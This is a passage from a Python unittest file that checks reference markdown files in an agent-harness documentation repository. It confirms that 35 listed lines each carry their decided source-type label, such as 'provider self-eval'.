    ("unhobbling-agent-harnesses/references/evidence.md", "| Undersized token budgets |", "provider self-eval"),
    ("unhobbling-agent-harnesses/references/evidence.md", "Claude Code (not the support-desk benchmark", "provider self-eval"),
    ("unhobbling-agent-harnesses/references/worked-example.md", "Remove the reviewer call after every step", "provider self-eval"),
    ("unhobbling-agent-harnesses/references/worked-example.md", "Accuracy on the frozen set matches or beats", "provider self-eval"),
]


class DecidedSourceTypesTest(unittest.TestCase):
    """Each line 0.27.0 left without a source type names the one decided for it."""

    def test_thirty_five_lines_were_decided(self):
        self.assertEqual(len(DECIDED_SOURCE_TYPES), 35)

    def test_each_decided_line_names_its_source_type(self):
        for rel, words, source_type in DECIDED_SOURCE_TYPES:
            with self.subTest(file=rel, line=words):
                with open(os.path.join(REPO_ROOT, rel), encoding="utf-8") as handle:
                    lines = [line for line in handle.read().split("\n") if words in line]
                self.assertEqual(len(lines), 1, "the words must find exactly one line")
                self.assertIn(source_type, lines[0])


if __name__ == "__main__":
    unittest.main()
